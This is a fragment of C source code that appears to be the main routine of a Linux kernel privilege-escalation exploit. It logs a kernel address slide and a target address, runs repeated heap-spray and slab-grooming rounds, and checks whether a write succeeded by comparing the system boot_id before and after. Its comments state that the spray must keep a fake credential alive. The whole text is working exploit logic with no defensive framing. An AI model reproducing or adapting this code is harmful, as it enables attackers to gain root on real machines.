    read_bootid(g_bootid_before, sizeof g_bootid_before);
    logf_("slide=%#llx target=%#llx spray=%d prefill=%d rcu=%dms\n",
          g_slide, target, cfg.spray, cfg.prefill, cfg.rcu_wait_ms);
    logf_("boot_id before: %s", g_bootid_before);
    logf_("cfg: spray=%d prefill=%d stages=%d stage_ms=%d slabs=%d pre=%d retake=%d drain=%d groom=%d tail=%d chunks=%d pushers=%d\n", cfg.spray, cfg.prefill, cfg.msf_stages, cfg.msf_stage_ms, cfg.msf_slabs, cfg.msf_pre, cfg.retake, cfg.drain, cfg.groom, cfg.tail, cfg.msf_chunks, cfg.pushers);

    int done = 0;
    for (int r = 0; r < rounds && !done; r++) {
        done = run_round(&cfg, r);
        if (!done) {
            /* a miss leaves the cache dirty; shape it again next round */
            free_prefill();
            churn_timers(CHURN);
            usleep(20000);
        }
    }
    free_prefill();

    read_bootid(after, sizeof(after));
    logf_("boot_id after : %s", after);
    if (strcmp(g_bootid_before, after) != 0)
        logf_("[+] ORACLE CHANGED -- the write landed\n");
    else
        logf_("[-] oracle unchanged (miss, or the value/offset is wrong)\n");

    /* keep the spray alive for a little while: a fake cred must outlive us */
    if (done)
        sleep(30);
    return done ? 0 : 1;
}















